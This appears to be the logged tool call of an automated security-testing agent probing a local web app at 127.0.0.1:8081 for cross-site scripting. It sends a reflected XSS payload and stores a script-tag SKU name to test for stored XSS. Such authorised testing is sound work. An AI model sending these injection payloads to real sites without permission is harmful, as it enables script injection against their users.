# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"xss_url_reflect","params":{"form":{"url":"\"\u003e\u003cscript\u003ealert(1)\u003c/script\u003e"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"url 回显到 value 属性的反射型 XSS 探测","tool_name":"do_http_request"},{"identifier":"xss_add_stored","params":{"form":{"description":"xss-desc","name":"\u003cscript\u003ealert(2)\u003c/script\u003e","sku":"XSS-SKU-1"},"method":"POST","redirect-times":0,"timeout":15,"url":"http://127.0.0.1:8081/sku_add.php"},"reason":"写入含 HTML 的 SKU 名称，为存储型 XSS 对照准备","tool_name":"do_http_request"}],"identifier":"probe_xss"}
```

